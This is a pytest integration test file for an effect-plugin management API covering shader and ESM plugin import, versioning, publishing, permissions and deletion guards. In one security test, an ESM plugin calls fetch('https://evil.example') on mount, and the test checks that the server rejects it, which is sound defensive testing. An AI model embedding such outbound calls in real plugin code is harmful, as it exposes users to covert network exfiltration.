"""特效插件管理与 schemaVersion=2 模型特效 API 集成测试。"""

import base64
import io
import json
import uuid
from typing import Any, cast
from unittest.mock import AsyncMock
from zipfile import ZipFile

import httpx
import pytest
from conftest import SignHeaders
from fastapi import FastAPI
from sqlalchemy.ext.asyncio import AsyncSession

from integration.asset_fixtures import PNG
from integration.test_assets_api import ASSETS_URL, data_of, make_asset
from lib.objectstore import ObjectStoreError
from lib.testing import FakeObjectStore
from platform_server.apps.assets import keys
from platform_server.apps.assets.catalog import ASSET_VIEW
from platform_server.apps.assets.crud import effect_plugin as plugin_crud
from platform_server.apps.assets.deps import get_effect_plugin_esm_enabled
from platform_server.apps.assets.services.builtin_plugins import (
    builtin_plugin_id,
    seed_builtin_effect_plugins,
)

pytestmark = pytest.mark.requires_postgres
PLUGINS_URL = "/api/v1/platform/effect-plugins"  # 插件管理接口前缀
VERT_GLSL = "void main(){gl_Position=vec4(position,1.0);}"  # 顶点着色器
# 片元着色器
FRAG_GLSL = "uniform vec3 uColor;void main(){gl_FragColor=vec4(uColor,0.8);}"
ESM_CODE = (  # ESM 插件测试源码
    "export default function createEffectPlugin() {"
    " return { mount() {}, update() {}, dispose() {} }; }"
)


def _zip_b64(files: dict[str, str | bytes]) -> str:
    """将文件映射打包为 Base64 ZIP 字符串。Args: files。"""
    buffer = io.BytesIO()
    with ZipFile(buffer, "w") as archive:
        for name, content in files.items():
            archive.writestr(name, content)
    return base64.b64encode(buffer.getvalue()).decode("ascii")


def _shader_archive(
    *,
    slug: str = "custom.liquid-level",
    version: str = "1.0.0",
    thumbnail: str = "",
) -> str:
    """构造测试用着色器插件包。Args: slug, version, thumbnail。"""
    manifest: dict[str, Any] = {
        "apiVersion": 1,
        "slug": slug,
        "name": "液位着色器特效",
        "version": version,
        "category": "fluid",
        "runtime": "shader",
        "entry": "shader.json",
        "description": "测试用着色器插件",
        "thumbnail": thumbnail,
        "tags": ["液位", "shader"],
        "variables": [{"key": "level", "label": "液位", "defaultValue": 55}],
        "configSchema": {
            "groups": [{"key": "visual", "label": "视觉外观"}],
            "fields": [
                {
                    "key": "liquidColor",
                    "label": "液体颜色",
                    "type": "color",
                    "group": "visual",
                    "default": "#00d2ff",
                }
            ],
        },
    }
    shader_spec = {
        "geometry": {"kind": "cylinder", "size": [1.0, 2.0, 1.0]},
        "material": {
            "vertexShader": "shaders/liquid.vert.glsl",
            "fragmentShader": "shaders/liquid.frag.glsl",
        },
        "uniforms": {"uColor": {"type": "color", "source": "$config.color"}},
    }
    files: dict[str, str | bytes] = {
        "plugin.json": json.dumps(manifest),
        "shader.json": json.dumps(shader_spec),
        "shaders/liquid.vert.glsl": VERT_GLSL,
        "shaders/liquid.frag.glsl": FRAG_GLSL,
    }
    if thumbnail:
        files[thumbnail] = PNG
    return _zip_b64(files)


def _esm_archive(
    *, slug: str = "custom.beacon-ring", version: str = "1.0.0"
) -> str:
    """构造测试用 ESM 插件包。Args: slug, version。"""
    manifest = {
        "apiVersion": 1,
        "slug": slug,
        "name": "旋转状态光环",
        "version": version,
        "category": "indicator",
        "runtime": "esm",
        "entry": "entry.mjs",
        "description": "测试用 ESM 插件",
    }
    return _zip_b64(
        {"plugin.json": json.dumps(manifest), "entry.mjs": ESM_CODE}
    )


def _v2_effect_body(
    plugins: list[dict[str, object]], *, name: str = "液位可视化方案"
) -> dict[str, object]:
    """构造 v2 模型特效请求体。Args: plugins, name。"""
    return {
        "name": name,
        "description": "使用 shader 插件",
        "definition": {
            "schemaVersion": 2,
            "name": name,
            "variables": [
                {"key": "level", "label": "液位", "defaultValue": 55}
            ],
            "plugins": plugins,
        },
    }


async def _import_shader(
    client: httpx.AsyncClient,
    *,
    slug: str,
    version: str = "1.0.0",
    should_auto_publish: bool = False,
    thumbnail: str = "",
) -> dict[str, Any]:
    """导入着色器插件包。
    Args: client, slug, version, should_auto_publish, thumbnail。
    """
    response = await client.post(
        f"{PLUGINS_URL}:import",
        json={
            "filename": f"{slug}-{version}.dtefx.zip",
            "archive_base64": _shader_archive(
                slug=slug, version=version, thumbnail=thumbnail
            ),
            "auto_publish": should_auto_publish,
            "release_notes": f"版本 {version}",
        },
    )
    assert response.status_code == 201
    return cast(dict[str, Any], data_of(response))


async def test_builtin_seed_idempotency_and_protection(
    app_client: httpx.AsyncClient,
    db_session: AsyncSession,
) -> None:
    """内置插件播种、查询与保护。Args: app_client, db_session。"""
    first_added = await seed_builtin_effect_plugins(db_session)
    assert first_added >= 0
    second_added = await seed_builtin_effect_plugins(db_session)
    assert second_added == 0
    await db_session.commit()

    listed = await app_client.get(PLUGINS_URL, params={"source": "builtin"})
    assert listed.status_code == 200
    slugs = {item["slug"] for item in data_of(listed)["items"]}
    assert {"builtin.airflow", "builtin.material-theme-xray"} <= slugs

    airflow_id = builtin_plugin_id("builtin.airflow")
    detail = await app_client.get(f"{PLUGINS_URL}/{airflow_id}")
    assert detail.status_code == 200
    assert data_of(detail)["versions"][0]["public_base_url"] == ""

    republished = await app_client.post(
        f"{PLUGINS_URL}/{airflow_id}/versions/1.0.0:publish"
    )
    assert republished.status_code == 200

    for action in ("deprecate", "disable"):
        blocked = await app_client.post(
            f"{PLUGINS_URL}/{airflow_id}/versions/1.0.0:{action}"
        )
        assert (blocked.status_code, blocked.json()["code"]) == (400, 41517)

    deleted = await app_client.delete(
        f"{PLUGINS_URL}/{airflow_id}/versions/1.0.0"
    )
    assert (deleted.status_code, deleted.json()["code"]) == (400, 41517)


async def test_list_filters_detail_and_not_found_endpoints(
    app_client: httpx.AsyncClient,
) -> None:
    """插件目录过滤、详情与缺失响应。Args: app_client。"""
    imported = await _import_shader(app_client, slug="custom.filter-shader")
    plugin_id = imported["plugin"]["id"]
    esm_resp = await app_client.post(
        f"{PLUGINS_URL}:import",
        json={
            "filename": "beacon.dtefx.zip",
            "archive_base64": _esm_archive(slug="custom.filter-esm"),
            "auto_publish": True,
        },
    )
    assert esm_resp.status_code == 201

    matched = await app_client.get(
        PLUGINS_URL,
        params={
            "category": "fluid",
            "runtime": "shader",
            "source": "uploaded",
            "status": "draft",
            "q": "液位",
        },
    )
    assert [item["slug"] for item in data_of(matched)["items"]] == [
        "custom.filter-shader"
    ]

    empty = await app_client.get(PLUGINS_URL, params={"q": "不会命中的关键词"})
    assert data_of(empty)["items"] == []
    assert data_of(empty)["total"] == 0
    detail = await app_client.get(f"{PLUGINS_URL}/{plugin_id}")
    assert len(data_of(detail)["versions"]) == 1

    missing_id = uuid.uuid4()
    for method, path in (
        ("GET", f"{PLUGINS_URL}/{missing_id}"),
        ("POST", f"{PLUGINS_URL}/{missing_id}/versions/1.0.0:publish"),
        ("POST", f"{PLUGINS_URL}/{missing_id}/versions/1.0.0:deprecate"),
        ("POST", f"{PLUGINS_URL}/{missing_id}/versions/1.0.0:disable"),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/9.9.9:publish"),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/9.9.9:deprecate"),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/9.9.9:disable"),
    ):
        response = await app_client.request(method, path)
        assert (response.status_code, response.json()["code"]) == (404, 41514)

    for path in (
        f"{PLUGINS_URL}/{missing_id}/versions/1.0.0",
        f"{PLUGINS_URL}/{plugin_id}/versions/9.9.9",
    ):
        assert (await app_client.delete(path)).status_code == 204


def _plugin_ref(key: str, slug: str, version: str) -> dict[str, object]:
    """构造特效中的插件引用条目。Args: key, slug, version。"""
    return {
        "key": key,
        "label": key,
        "pluginSlug": slug,
        "pluginVersion": version,
    }


async def test_multiversion_import_and_idempotent_publish(
    app_client: httpx.AsyncClient,
    object_store: FakeObjectStore,
) -> None:
    """校验非法包、冲突与幂等发布。Args: app_client, object_store。"""
    bad_b64 = await app_client.post(
        f"{PLUGINS_URL}:import",
        json={"filename": "bad.zip", "archive_base64": "!!!not-base64!!!"},
    )
    assert (bad_b64.status_code, bad_b64.json()["code"]) == (400, 41510)

    slug = "custom.multi-ver"
    v1 = await _import_shader(app_client, slug=slug, version="1.0.0")
    plugin_id = v1["plugin"]["id"]

    dup = await app_client.post(
        f"{PLUGINS_URL}:import",
        json={
            "filename": "dup.dtefx.zip",
            "archive_base64": _shader_archive(slug=slug, version="1.0.0"),
        },
    )
    assert (dup.status_code, dup.json()["code"]) == (409, 41515)

    v11 = await _import_shader(
        app_client, slug=slug, version="1.1.0", thumbnail="thumb.png"
    )
    assert v11["plugin"]["latest_version"] == "1.1.0"
    assert "/versions/1.1.0/files/thumb.png" in v11["plugin"]["thumbnail_url"]

    v12 = await _import_shader(
        app_client, slug=slug, version="1.2.0", should_auto_publish=True
    )
    p12 = v12["plugin"]
    assert (p12["latest_version"], p12["status"]) == ("1.2.0", "published")
    assert p12["thumbnail_url"] == ""
    v13 = await _import_shader(
        app_client, slug=slug, version="1.3.0", thumbnail="thumb.png"
    )
    p13 = v13["plugin"]
    assert (p13["latest_version"], p13["thumbnail_url"]) == ("1.2.0", "")

    pub_url = f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:publish"
    assert (await app_client.post(pub_url)).status_code == 200
    assert (await app_client.post(pub_url)).status_code == 200
    pub_key = keys.effect_plugin_public_key(
        uuid.UUID(plugin_id), "1.0.0", "shader.json"
    )
    assert await object_store.stat(pub_key) is not None


async def test_multiversion_status_aggregation_and_partial_delete(
    app_client: httpx.AsyncClient,
) -> None:
    """多版本状态聚合与分步删除清理。Args: app_client。"""
    slug = "custom.status-agg"
    v1 = await _import_shader(
        app_client, slug=slug, version="1.0.0", should_auto_publish=True
    )
    await _import_shader(
        app_client, slug=slug, version="1.1.0", should_auto_publish=True
    )
    plugin_id = v1["plugin"]["id"]

    await app_client.post(f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:disable")
    detail_pub = data_of(await app_client.get(f"{PLUGINS_URL}/{plugin_id}"))
    assert detail_pub["status"] == "published"

    await app_client.post(f"{PLUGINS_URL}/{plugin_id}/versions/1.1.0:deprecate")
    detail_dep = data_of(await app_client.get(f"{PLUGINS_URL}/{plugin_id}"))
    assert detail_dep["status"] == "deprecated"

    await app_client.post(f"{PLUGINS_URL}/{plugin_id}/versions/1.1.0:disable")
    detail_dis = data_of(await app_client.get(f"{PLUGINS_URL}/{plugin_id}"))
    assert detail_dis["status"] == "disabled"

    del_one = await app_client.delete(
        f"{PLUGINS_URL}/{plugin_id}/versions/1.1.0"
    )
    assert del_one.status_code == 204
    remaining = data_of(await app_client.get(f"{PLUGINS_URL}/{plugin_id}"))
    assert remaining["latest_version"] == "1.0.0"

    del_last = await app_client.delete(
        f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0"
    )
    assert del_last.status_code == 204
    gone = await app_client.get(f"{PLUGINS_URL}/{plugin_id}")
    assert gone.status_code == 404


async def test_import_and_publish_storage_and_db_failure_paths(
    app_client: httpx.AsyncClient,
    object_store: FakeObjectStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """存储与落库故障回滚。Args: app_client, object_store, monkeypatch。"""
    draft = await _import_shader(app_client, slug="custom.store-fail")
    plugin_id = draft["plugin"]["id"]

    with monkeypatch.context() as scoped:
        scoped.setattr(
            object_store,
            "put_bytes",
            AsyncMock(side_effect=ObjectStoreError("put failed")),
        )
        failed_import = await app_client.post(
            f"{PLUGINS_URL}:import",
            json={
                "filename": "fail.dtefx.zip",
                "archive_base64": _shader_archive(slug="custom.put-down"),
            },
        )
        assert (failed_import.status_code, failed_import.json()["code"]) == (
            503,
            51501,
        )

    with monkeypatch.context() as scoped:
        scoped.setattr(
            object_store,
            "copy",
            AsyncMock(side_effect=ObjectStoreError("copy failed")),
        )
        failed_pub = await app_client.post(
            f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:publish"
        )
        assert (failed_pub.status_code, failed_pub.json()["code"]) == (
            503,
            51501,
        )

    with monkeypatch.context() as scoped:
        scoped.setattr(
            plugin_crud,
            "insert_version",
            AsyncMock(side_effect=RuntimeError("db boom")),
        )
        with pytest.raises(RuntimeError, match="db boom"):
            await app_client.post(
                f"{PLUGINS_URL}:import",
                json={
                    "filename": "rollback.dtefx.zip",
                    "archive_base64": _shader_archive(slug="custom.db-fail"),
                },
            )
    staged = await object_store.list_prefix("staging/effect-plugins/")
    assert all(plugin_id in key for key in staged)


async def test_bundle_file_read_paths_fallbacks_and_errors(
    app_client: httpx.AsyncClient,
    object_store: FakeObjectStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """读取包文件及异常路径。Args: app_client, object_store, monkeypatch。"""
    imported = await _import_shader(app_client, slug="custom.file-read")
    plugin_id = uuid.UUID(imported["plugin"]["id"])
    file_url = f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0/files/shader.json"

    draft_file = await app_client.get(file_url)
    assert draft_file.status_code == 200
    assert draft_file.headers["cache-control"] == "no-store"
    assert draft_file.headers["x-content-type-options"] == "nosniff"
    await app_client.post(f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:publish")
    assert (await app_client.get(file_url)).status_code == 200
    pub_key = keys.effect_plugin_public_key(plugin_id, "1.0.0", "shader.json")
    stage_key = keys.effect_plugin_staging_key(
        plugin_id, "1.0.0", "shader.json"
    )
    raw = await object_store.get_bytes(pub_key)
    await object_store.delete(pub_key)
    await object_store.put_bytes(
        stage_key, raw, content_type="application/json"
    )
    assert (await app_client.get(file_url)).status_code == 200

    await object_store.delete(stage_key)
    assert (await app_client.get(file_url)).status_code == 404
    assert (
        await app_client.get(
            f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0/files/not-listed.json"
        )
    ).status_code == 404
    assert (
        await app_client.get(
            f"{PLUGINS_URL}/{plugin_id}/versions/9.9.9/files/shader.json"
        )
    ).status_code == 404

    bad_path = await app_client.get(
        f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0/files/a%5Cb.json"
    )
    assert (bad_path.status_code, bad_path.json()["code"]) == (400, 41510)

    with monkeypatch.context() as scoped:
        scoped.setattr(
            object_store,
            "get_bytes",
            AsyncMock(side_effect=ObjectStoreError("read failed")),
        )
        store_down = await app_client.get(file_url)
        assert (store_down.status_code, store_down.json()["code"]) == (
            503,
            51501,
        )


async def test_v2_model_effect_stamps_plugin_and_guards_delete(
    app_client: httpx.AsyncClient,
    object_store: FakeObjectStore,
    db_session: AsyncSession,
) -> None:
    """特效绑定与删除守卫。Args: app_client, object_store, db_session。"""
    slug = "custom.liquid-v2-guard"
    v1 = await _import_shader(
        app_client, slug=slug, version="1.0.0", should_auto_publish=True
    )
    await _import_shader(
        app_client, slug=slug, version="2.0.0", should_auto_publish=True
    )
    plugin_id = v1["plugin"]["id"]

    assert await plugin_crud.resolve_versions_by_pairs(db_session, []) == {}
    partial = await plugin_crud.resolve_versions_by_pairs(
        db_session, [(slug, "1.0.0")]
    )
    assert list(partial.keys()) == [(slug, "1.0.0")]

    await app_client.post(f"{PLUGINS_URL}/{plugin_id}/versions/2.0.0:deprecate")
    asset = await make_asset(app_client, object_store, name="储罐.glb")
    asset_id = asset["id"]

    created = await app_client.post(
        f"{ASSETS_URL}/{asset_id}/effects",
        json=_v2_effect_body(
            [
                _plugin_ref("tank_a", slug, "1.0.0"),
                _plugin_ref("tank_b", slug, "1.0.0"),
                _plugin_ref("tank_c", slug, "2.0.0"),
            ]
        ),
    )
    assert created.status_code == 201
    effect_id = data_of(created)["id"]
    base = f"{ASSETS_URL}/{asset_id}/effects"
    assert len(data_of(await app_client.get(base))) == 1
    assert (await app_client.get(f"{base}/{effect_id}")).status_code == 200
    defn = data_of(await app_client.get(f"{base}/{effect_id}/definition"))
    assert defn["plugins"][0]["pluginId"] == plugin_id
    assert defn["plugins"][0]["checksum"] == v1["version"]["checksum"]

    blocked = await app_client.delete(
        f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0"
    )
    assert (blocked.status_code, blocked.json()["code"]) == (409, 41516)

    cleared = await app_client.patch(
        f"{base}/{effect_id}",
        json={
            "name": "切换回 v1",
            "definition": {"schemaVersion": 1, "name": "切换回 v1"},
        },
    )
    assert cleared.status_code == 200
    assert (
        await app_client.delete(f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0")
    ).status_code == 204
    assert (await app_client.delete(f"{base}/{effect_id}")).status_code == 204


async def test_v2_model_effect_rejects_bad_refs_and_definition_errors(
    app_client: httpx.AsyncClient,
    object_store: FakeObjectStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """非法引用与定义错误。Args: app_client, object_store, monkeypatch。"""
    slug = "custom.draft-only"
    await _import_shader(app_client, slug=slug, version="1.0.0")
    asset = await make_asset(app_client, object_store, name="反应釜.glb")
    asset_id = asset["id"]

    for bad_slug, bad_ver in (("custom.missing", "1.0.0"), (slug, "1.0.0")):
        rejected = await app_client.post(
            f"{ASSETS_URL}/{asset_id}/effects",
            json=_v2_effect_body(
                [
                    {
                        "key": "layer_a",
                        "label": "层",
                        "pluginSlug": bad_slug,
                        "pluginVersion": bad_ver,
                    }
                ]
            ),
        )
        assert (rejected.status_code, rejected.json()["code"]) == (400, 41509)

    created = await app_client.post(
        f"{ASSETS_URL}/{asset_id}/effects",
        json={
            "name": "基础方案",
            "definition": {"schemaVersion": 1, "name": "基础方案"},
        },
    )
    effect_id = data_of(created)["id"]
    defn_url = f"{ASSETS_URL}/{asset_id}/effects/{effect_id}/definition"

    missing_defn = await app_client.get(
        f"{ASSETS_URL}/{asset_id}/effects/{uuid.uuid4()}/definition"
    )
    assert (missing_defn.status_code, missing_defn.json()["code"]) == (
        404,
        41508,
    )

    effect_key = keys.model_effect_key(
        uuid.UUID(asset_id), uuid.UUID(effect_id)
    )
    await object_store.put_bytes(
        effect_key, b"[]", content_type="application/json"
    )
    corrupt = await app_client.get(defn_url)
    assert (corrupt.status_code, corrupt.json()["code"]) == (400, 41509)

    await object_store.delete(effect_key)
    missing_object = await app_client.get(defn_url)
    assert (missing_object.status_code, missing_object.json()["code"]) == (
        404,
        41508,
    )

    with monkeypatch.context() as scoped:
        scoped.setattr(
            object_store,
            "get_bytes",
            AsyncMock(side_effect=ObjectStoreError("storage down")),
        )
        store_down = await app_client.get(defn_url)
        assert (store_down.status_code, store_down.json()["code"]) == (
            503,
            51501,
        )


async def test_esm_disabled_gate_and_security_rejection(
    app_client: httpx.AsyncClient,
) -> None:
    """ESM 禁用闸门与恶意包拒收。Args: app_client。"""
    evil = _zip_b64(
        {
            "plugin.json": json.dumps(
                {
                    "apiVersion": 1,
                    "slug": "custom.bad-esm",
                    "name": "恶意插件",
                    "version": "1.0.0",
                    "category": "custom",
                    "runtime": "esm",
                    "entry": "entry.mjs",
                }
            ),
            "entry.mjs": (
                "export default function f(){"
                "return { mount(){ fetch('https://evil.example'); } };}"
            ),
        }
    )
    rejected = await app_client.post(
        f"{PLUGINS_URL}:import",
        json={"filename": "bad.dtefx.zip", "archive_base64": evil},
    )
    assert (rejected.status_code, rejected.json()["code"]) == (400, 41512)

    draft_esm = await app_client.post(
        f"{PLUGINS_URL}:import",
        json={
            "filename": "beacon-draft.dtefx.zip",
            "archive_base64": _esm_archive(slug="custom.esm-draft"),
            "auto_publish": False,
        },
    )
    assert draft_esm.status_code == 201
    esm_plugin_id = data_of(draft_esm)["plugin"]["id"]
    transport = app_client._transport  # pyright: ignore[reportPrivateUsage]
    assert isinstance(transport, httpx.ASGITransport)
    overrides = cast(FastAPI, transport.app).dependency_overrides
    overrides[get_effect_plugin_esm_enabled] = lambda: False
    try:
        blocked_import = await app_client.post(
            f"{PLUGINS_URL}:import",
            json={
                "filename": "beacon.dtefx.zip",
                "archive_base64": _esm_archive(),
            },
        )
        assert (blocked_import.status_code, blocked_import.json()["code"]) == (
            403,
            41513,
        )

        blocked_pub = await app_client.post(
            f"{PLUGINS_URL}/{esm_plugin_id}/versions/1.0.0:publish"
        )
        assert (blocked_pub.status_code, blocked_pub.json()["code"]) == (
            403,
            41513,
        )
    finally:
        overrides.pop(get_effect_plugin_esm_enabled, None)


async def test_effect_plugin_permission_boundaries(
    app_client: httpx.AsyncClient,
    sign: SignHeaders,
) -> None:
    """插件读写与访问权限边界。Args: app_client, sign。"""
    imported = await _import_shader(app_client, slug="custom.perm-check")
    plugin_id = imported["plugin"]["id"]

    view_headers = sign([ASSET_VIEW])
    for path in (
        PLUGINS_URL,
        f"{PLUGINS_URL}/{plugin_id}",
        f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0/files/shader.json",
    ):
        assert (
            await app_client.get(path, headers=view_headers)
        ).status_code == 200

    for method, path, payload in (
        (
            "POST",
            f"{PLUGINS_URL}:import",
            {
                "filename": "p.dtefx.zip",
                "archive_base64": _shader_archive(slug="custom.denied"),
            },
        ),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:publish", None),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:deprecate", None),
        ("POST", f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0:disable", None),
        ("DELETE", f"{PLUGINS_URL}/{plugin_id}", None),
        ("DELETE", f"{PLUGINS_URL}/{plugin_id}/versions/1.0.0", None),
    ):
        response = await app_client.request(
            method, path, json=payload, headers=view_headers
        )
        assert response.status_code == 403

    empty_headers = sign([])
    assert (
        await app_client.get(PLUGINS_URL, headers=empty_headers)
    ).status_code == 403
    assert (
        await app_client.get(
            f"{PLUGINS_URL}/{plugin_id}", headers=empty_headers
        )
    ).status_code == 403


async def test_delete_whole_effect_plugin_guards_and_cleans_all_versions(
    app_client: httpx.AsyncClient,
    db_session: AsyncSession,
    object_store: FakeObjectStore,
) -> None:
    """整包删除守卫与清理。Args: app_client, db_session, object_store。"""
    assert (
        await app_client.delete(f"{PLUGINS_URL}/{uuid.uuid4()}")
    ).status_code == 204
    await seed_builtin_effect_plugins(db_session)
    await db_session.commit()
    builtins = data_of(
        await app_client.get(PLUGINS_URL, params={"source": "builtin"})
    )["items"]
    blocked_builtin = await app_client.delete(
        f"{PLUGINS_URL}/{builtins[0]['id']}"
    )
    assert (blocked_builtin.status_code, blocked_builtin.json()["code"]) == (
        400,
        41517,
    )
    slug = "custom.whole-delete"
    v1 = await _import_shader(
        app_client, slug=slug, version="1.0.0", should_auto_publish=True
    )
    plugin_id = v1["plugin"]["id"]
    await _import_shader(app_client, slug=slug, version="2.0.0")
    pid = uuid.UUID(plugin_id)
    v1_pub = keys.effect_plugin_public_key(pid, "1.0.0", "shader.json")
    v2_stg = keys.effect_plugin_staging_key(pid, "2.0.0", "shader.json")
    assert await object_store.stat(v1_pub) is not None
    assert await object_store.stat(v2_stg) is not None

    asset = await make_asset(app_client, object_store, name="守卫测试机.glb")
    asset_id = asset["id"]
    created = await app_client.post(
        f"{ASSETS_URL}/{asset_id}/effects",
        json=_v2_effect_body(
            [_plugin_ref("slot1", slug, "1.0.0")], name="占用液位特效"
        ),
    )
    assert created.status_code == 201
    effect_id = data_of(created)["id"]

    png_b64 = base64.b64encode(PNG).decode("ascii")
    cover_resp = await app_client.post(
        f"{PLUGINS_URL}/{plugin_id}:thumbnail",
        json={"data_url": f"data:image/png;base64,{png_b64}"},
    )
    assert cover_resp.status_code == 200
    cover_key = keys.effect_plugin_thumbnail_key(pid, "png")
    assert await object_store.stat(cover_key) is not None

    refs_resp = await app_client.get(f"{PLUGINS_URL}/{plugin_id}/references")
    assert len(data_of(refs_resp)) == 1

    blocked = await app_client.delete(f"{PLUGINS_URL}/{plugin_id}")
    assert (blocked.status_code, blocked.json()["code"]) == (409, 41516)
    assert "守卫测试机.glb/占用液位特效" in blocked.json()["message"]

    assert (
        await app_client.delete(f"{ASSETS_URL}/{asset_id}/effects/{effect_id}")
    ).status_code == 204
    assert (
        await app_client.delete(f"{PLUGINS_URL}/{plugin_id}")
    ).status_code == 204
    assert (
        await app_client.get(f"{PLUGINS_URL}/{plugin_id}")
    ).status_code == 404
    assert await object_store.stat(v1_pub) is None
    assert await object_store.stat(v2_stg) is None
    assert await object_store.stat(cover_key) is None
